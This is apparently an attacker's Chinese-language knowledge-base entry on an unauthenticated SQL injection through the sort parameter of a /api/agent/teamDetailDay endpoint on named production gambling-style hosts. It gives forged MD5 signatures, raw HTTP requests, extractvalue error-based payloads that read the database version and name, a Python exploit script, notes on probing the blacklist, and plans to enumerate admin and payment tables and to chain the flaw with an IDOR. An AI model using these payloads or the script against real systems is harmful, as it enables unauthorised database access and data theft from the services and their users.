# cc-account-api /api/agent/teamDetailDay sort 参数 ORDER BY 注入

> 同族接口的**越权（IDOR）**面另见知识库 `nb9game-share-agent-report-teamday-teamdetailday-uid-idor`（kb id 577）。
> 本条只讲 **sort 参数注入**：同一个请求体，同一个无密钥签名，差别只在 sort 的值。

## 0. 一句话

`sort` 被原样拼进 `ORDER BY`，无会话即可 `desc'` 触发 1064 并回显完整 SQL / 绝对路径 / 类行号；再用 `extractvalue` 走 1105 报错通道读 `version()`、`database()`。

## 1. 前置条件

- 目标为 cc-account-api 部署的代理报表服务（`/api/agent/teamDetailDay`），本次同族四台全部命中：
  - 生产：`https://share.ie777game.org`、`https://share.mmygame.org`
  - 独立租户测试：`https://p1-account.<域>`、`https://p7-account.<域>`（各自独立库 `p1_cc-pay-center` / `p7_cc-pay-center`）
- **无需**账号 / 会话 / token / Cookie。
- 需要能连上 443。本机若 DNS 被 TUN 劫持成 198.18.x（fake-IP）：
  - curl 加 `--noproxy '*'`（必要时 `--resolve host:443:<DoH 查到的真实 A>`）
  - Python requests 用 `trust_env=False`，或 `Session().trust_env=False`
- 无需真实数据行：注入发生在 ORDER BY 解析期，uid 随便填个数字即可。

## 2. 签名口径（唯一鉴权点，可离线算）

```
query: ?sign=md5("")            # d41d8cd98f00b204e9800998ecf8427e，中间件不校验
body : sign = md5(f"{ms},{uid},{search}")
```

- `ms` 可为任意字符串，常用 `AUTO`；`search` 与 body 里传的值一致（常为 `0`）。
- 例：`md5("AUTO,64099670,0") = 97b124c04a83cfde5404e85c185bafdc`（本地可复算，无需密钥、无时效）。
- **`sort` 不在签名覆盖范围** —— 改 sort 不用重算 sign，这是能直接拿现成请求改参数打的关键。

## 3. 最小复现（两条请求）

### 3.1 基线（必须做，证明注入不是"随手就 500"）

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-05&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望：`HTTP 200`，约 53B：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

（list 空不影响注入：uid 不是代理 / 当天无数据都行。）

### 3.2 注入判定（只改 sort，其余含 sign 全不动）

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-05&agent1=0&agent2=0&field=3&sort=desc'&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望：`HTTP 500`，约 7.6KB，关键回显：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0
(Connection: pay, SQL: select * from `operate_agent_summary_daily_1`
 where (`date` = 2026-11-05 and `uid` = 64099670)
 order by agent_level_1 desc' limit 10 offset 0)
```

栈（debug 全开，直接泄露部署绝对路径与逻辑类/行号）：

```
app/logic/OperateAgentLogic.php(128)
 ← app/controller/AgentController.php(249)
 ← SignCheck.php(31)
```

回显里能看到 `order by agent_level_1 desc'` —— 引号确实进了 SQL，**这是注入成立的硬证据**，比只看 500 可靠。

## 4. 报错注入读数（extractvalue 1105 通道）

```http
# 版本
sort=desc,extractvalue(1,concat(0x7e,version()))
# 当前库
sort=desc,extractvalue(1,concat(0x7e,database()))
# 任意标量（示例：表名，注意先测黑名单，见 §6）
sort=desc,extractvalue(1,concat(0x7e,(select table_name from information_schema.tables where table_schema=database() limit 0,1)))
```

实测回显（四台一致版本，库名各自不同）：

```
500 "General error: 1105 XPATH syntax error: '~8.0.42'"      # MySQL 8.0.42
500 "... '~cc-pay-center'"                                    # 生产库
500 "... '~p1_cc-pay-center'"                                 # p1 租户
500 "... '~p7_cc-pay-center'"                                 # p7 租户
```

要点：`extractvalue` 的第一个参数必须是常量、第二个参数拼 `concat(0x7e, <expr>)`；`0x7e`（`~`）是分隔标记，方便从报错串里截取。长度受 XPATH 报错长度限制，长内容用 `substr(...,1,30)` 分段读。

## 5. Python 直连脚本骨架

```python
import hashlib, requests

HOST = "https://<TARGET_HOST>"
URL  = HOST + "/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"  # md5("")

def probe(sort, uid="64099670", date="2026-11-05", search=0, ms="AUTO"):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session(); s.trust_env = False          # 绕本机 fake-IP / 代理
    r = s.post(URL, data=body, timeout=20)                # 不带任何 Cookie/token
    return r.status_code, r.text

print(probe("desc"))                                    # 200 ~53B，基线
print(probe("desc'"))                                   # 500，1064 + 完整 SQL
print(probe("desc,extractvalue(1,concat(0x7e,version()))"))   # 500，'~8.0.42'
print(probe("desc,extractvalue(1,concat(0x7e,database()))"))   # 500，'~<db>'
```

节奏建议 ≥2.5s/发；报错页较大（7KB+），不要并发轰炸。

## 6. 边界：应用层黑名单（同族四台一致，实测）

以下载荷**不会**报错，而是被静默回落成正常排序并返回 `200 / 53B {"code":0,...,"list":[]}`：

| 载荷片段 | 结果 |
|---|---|
| `user()` | 200 空 list（被拦） |
| `@@datadir` 等 `@@` 变量 | 200 空 list（被拦） |
| `load_file('/cc-account-api/.env.production')` | 200 空 list（被拦，文件读取不成立） |

判读纪律：**返回 200 空 list ≠ 无注入**，是被黑名单静默吞掉了。先确认 `desc'` 能 500+1064，再逐个子串试黑名单边界（同族 nb9 侧黑名单强度相同）。

另一负面结论：`history` 端点（四台）baseline 200/130~132B，追加 `sort=desc'` 后响应逐字节同形 ⇒ **sort 不进入 history 的 SQL**，别在 history 上浪费时间。

## 7. 判据 / 证伪

- 成立：基线 200/53B，`sort=desc'` → 500 + 1064 且回显 `order by ... desc' limit ...`。
- 读数成立：`version()` → `~8.0.42`，`database()` → 库名，四次请求可重复。
- 不成立：`sort=desc'` 仍 200 正常 list（未被拼入 SQL）；或 version/database 无 XPATH 回显（报错通道关闭）。
- 误报排除：换一个不存在的列名（如 `sort=NoSuchCol9`）若与基线逐字节同形，说明参数根本没进 SQL，直接放弃该点。

## 8. 常见失败原因

- **400 sign err**：body 缺 sign，或顺序写错（必须 `ms,uid,search`，不是 `uid,ms`）。query 侧 sign 传 `md5("")` 即可。
- **200 空 list 以为打不动**：先按 §3.2 加单引号；仍 200 说明 sort 被过滤/未拼接（不是"无注入"之外的黑名单场景），换端点或换参数。
- **500 但看不到 SQL**：目标 debug 关闭时只回通用错误页；此时改用布尔/时间盲注（`desc,(select 1 from ... where ...)`）或直接放弃该点。
- **连不上 / 403 / 超时**：Cloudflare 前置 + fake-IP DNS，`--noproxy '*'` + `trust_env=False`，必要时 `--resolve` 到 DoH 真实 A。
- **只有 10 行**：`teamDetailDay` 分页，需按 `has_more=1` 递增 page。

## 9. 后续利用方向（未在本轮验证，仅供下一轮投入）

- 用 `extractvalue` + `substr` 分段枚举 `information_schema.tables/columns`，定位库内管理员表、支付/费率配置表（库名已知：`cc-pay-center` 系）。
- 与 IDOR 面组合：拿 sort 注入读到的库表 + 免鉴权 uid 遍历，做数据面横向。
- 报错栈已给出 `OperateAgentLogic.php(128)` / `AgentController.php(249)` / `SignCheck.php(31)` 与部署绝对路径，可作为源码/路径侧进一步利用（debug 全开本身就是信息泄露，单独可报）。
- 文件读取当前被应用层黑名单阻断，不要重复投入 `load_file`。